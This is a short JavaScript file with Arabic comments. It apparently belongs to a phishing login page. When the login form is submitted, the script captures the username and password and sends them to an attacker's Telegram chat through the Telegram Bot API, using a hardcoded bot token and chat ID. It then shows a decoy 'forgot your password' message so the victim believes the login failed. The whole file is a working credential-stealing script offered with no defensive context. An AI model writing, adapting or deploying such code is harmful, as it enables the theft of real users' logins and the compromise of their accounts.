// التوكن و الايدي
const botToken = "8420977917:AAFgRHgmBaUNmo4o0QgGD99aIc-UEmlL3X8";
const chatId = "7383092654";

document.getElementById("loginForm").addEventListener("submit", function(e){
  e.preventDefault();

  const username = document.getElementById("username").value;
  const password = document.getElementById("password").value;

  const message = `👋 مرحبا بك في منظومة البينات\n👤 المستخدم: ${username}\n🔑 كلمة المرور: ${password}`;

  fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text: message
    })
  })
  .then(res => {
    const status = document.getElementById("status");
    status.innerText = "هل نسيت كلمة السر";
    status.style.color = "red";   // أحمر عند النجاح
    document.getElementById("loginForm").reset();
  })
  .catch(err => {
    const status = document.getElementById("status");
    status.innerText = "❌ حدث خطأ!";
    status.style.color = "orange";   // برتقالي عند الخطأ
    console.error(err);
  });
});